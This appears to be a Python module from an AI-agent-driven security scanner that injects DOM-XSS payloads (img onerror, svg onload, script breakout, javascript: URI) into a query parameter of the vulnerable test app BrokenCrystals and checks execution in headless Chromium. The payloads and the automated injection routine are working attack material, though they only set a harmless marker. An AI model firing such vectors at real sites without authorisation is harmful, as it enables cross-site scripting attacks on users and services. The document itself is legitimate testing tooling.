"""Headless-browser DOM-XSS probe — proves CLIENT-SIDE execution a response-body oracle can't.

BrokenCrystals' XSS at params like `videosrc`/`maptitle` never reflects in the HTTP response
(the server returns a static SPA shell); the injection fires only once the browser writes the
param into the live DOM. So we actually RENDER the injected URL in headless Chromium — routed
through the Go scope proxy like all other traffic — and detect whether an injected vector set a
unique sentinel on `window` (deterministic proof the script EXECUTED, not merely reflected).

Proof is never declared here: the tool records ``blackboard["dom_probes"]`` and the non-LLM
``dom-xss`` oracle (harness/oracles.py) decides the verdict from that recorded evidence —
preserving `confirmed ⟺ a passing non-LLM oracle`. If Chromium is unavailable the tool degrades
honestly (``executed: False``) and the oracle simply fails (no finding) — never a false confirm.
"""
from __future__ import annotations

import secrets
from typing import Any, Optional
from urllib.parse import quote

from ..httpc import Exchange
from ..harness.toolbox import ToolContext, Toolbox
from ._surface import query_target

# The sentinel a successfully-executing payload sets on the top window. A benign baseline must
# NOT set it (differential), and the tool generates a fresh random nonce per call.
_SENTINEL = "__rts_xss"


def _vectors(nonce: str) -> list[str]:
    """Executable DOM-XSS vectors, each of which — if it runs — sets window.top.<sentinel> to
    the nonce. Covers HTML-text, attribute-breakout, script-context and javascript:-URI sinks."""
    set_js = f"window.top.{_SENTINEL}='{nonce}'"
    return [
        f'"><img src=x onerror="{set_js}">',
        f"'><img src=x onerror={set_js}>",
        f'"></script><script>{set_js}</script>',
        f'"><svg onload="{set_js}">',
        f"javascript:{set_js}",
    ]


async def _run_headless(target_urls: list[str], baseline_url: str, nonce: str, *,
                        proxy: Optional[str], timeout_ms: int = 8000) -> dict[str, Any]:
    """Render each URL in headless Chromium (through the scope proxy) and report whether an
    injected vector EXECUTED (set window.top.<sentinel> == nonce). One browser launch, one page
    per URL. Never raises: a missing/failed browser returns {'unavailable': True}. Patched out in
    tests so the suite never launches a real browser."""
    try:
        from playwright.async_api import async_playwright
    except Exception as e:  # noqa: BLE001 — Chromium/Playwright not in this image
        return {"executed": False, "unavailable": True, "hit_url": None,
                "baseline_executed": False, "signal": f"playwright unavailable: {e}"}

    launch_kw: dict[str, Any] = {"headless": True}
    if proxy:
        launch_kw["proxy"] = {"server": proxy}
    try:
        async with async_playwright() as pw:
            browser = await pw.chromium.launch(**launch_kw)
            try:
                ctx = await browser.new_context(ignore_https_errors=True)

                async def _loads_sentinel(url: str) -> bool:
                    page = await ctx.new_page()
                    try:
                        await page.add_init_script(f"window.{_SENTINEL}=undefined")
                        try:
                            await page.goto(url, wait_until="load", timeout=timeout_ms)
                        except Exception:  # noqa: BLE001 — partial load is fine; still inspect
                            pass
                        await page.wait_for_timeout(350)
                        try:
                            return (await page.evaluate(f"window.{_SENTINEL}")) == nonce
                        except Exception:  # noqa: BLE001
                            return False
                    finally:
                        try:
                            await page.close()
                        except Exception:  # noqa: BLE001
                            pass

                baseline_executed = await _loads_sentinel(baseline_url)
                hit_url = None
                for url in target_urls:
                    if await _loads_sentinel(url):
                        hit_url = url
                        break
                return {"executed": hit_url is not None, "unavailable": False,
                        "hit_url": hit_url, "baseline_executed": baseline_executed,
                        "signal": "sentinel set by injected vector" if hit_url else "no vector executed"}
            finally:
                try:
                    await browser.close()
                except Exception:  # noqa: BLE001
                    pass
    except Exception as e:  # noqa: BLE001 — launch/proxy failure: degrade honestly
        return {"executed": False, "unavailable": True, "hit_url": None,
                "baseline_executed": False, "signal": f"browser launch failed: {type(e).__name__}: {e}"}


_DOM_XSS_SCHEMA = {
    "type": "object",
    "properties": {
        "endpoint": {"type": "string", "description": "route to attack (optional; defaults to the discovered query surface)"},
        "param": {"type": "string", "description": "query parameter to inject into (optional; defaults to the discovered param)"},
    },
    "required": [],
    "additionalProperties": False,
}


async def dom_xss_probe(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
    """Inject executable DOM-XSS vectors into the discovered query parameter and RENDER each in
    headless Chromium (through the scope proxy). Records a dom_probes entry proving whether a
    vector executed in the live DOM — the dom-xss oracle decides the verdict."""
    path, param = query_target(ctx, args)
    base = getattr(ctx.client, "base_url", "") or ""
    proxy = getattr(ctx.client, "proxy", None)
    nonce = secrets.token_hex(8)

    sep = "&" if "?" in path else "?"
    target_urls = [f"{base}{path}{sep}{quote(param)}={quote(v)}" for v in _vectors(nonce)]
    baseline_url = f"{base}{path}{sep}{quote(param)}=rtsbase{secrets.token_hex(4)}"

    result = await _run_headless(target_urls, baseline_url, nonce, proxy=proxy)

    # Record a synthetic exchange for the proving navigation so the oracle can anchor a Location.
    nav_url = result.get("hit_url") or (target_urls[0] if target_urls else base + path)
    ctx.client.log.append(Exchange(
        method="GET", url=nav_url, status=200, request_headers={}, request_body=None,
        response_headers={}, response_body="(headless DOM render; body not captured)"))
    ex_index = len(ctx.client.log) - 1

    probe = {
        "kind": "dom-xss", "executed": bool(result.get("executed")),
        "unavailable": bool(result.get("unavailable")), "nonce": nonce,
        "baseline_executed": bool(result.get("baseline_executed")),
        "endpoint": path, "param": param, "url": nav_url, "ex_index": ex_index,
        "signal": result.get("signal", ""),
    }
    ctx.blackboard.setdefault("dom_probes", []).append(probe)
    return {"executed": probe["executed"], "unavailable": probe["unavailable"],
            "param": param, "signal": probe["signal"]}


def register_browser_tools(toolbox: Toolbox) -> None:
    @toolbox.tool(
        "dom_xss_probe",
        "Render executable XSS vectors in headless Chromium (through the scope proxy) against the "
        "discovered query parameter and record whether a vector EXECUTED in the live DOM — proves "
        "client-side/DOM XSS that never reflects in the HTTP response. The oracle decides the verdict.",
        _DOM_XSS_SCHEMA,
    )
    async def _dom_xss(ctx: ToolContext, args: dict[str, Any]) -> dict[str, Any]:
        return await dom_xss_probe(ctx, args)
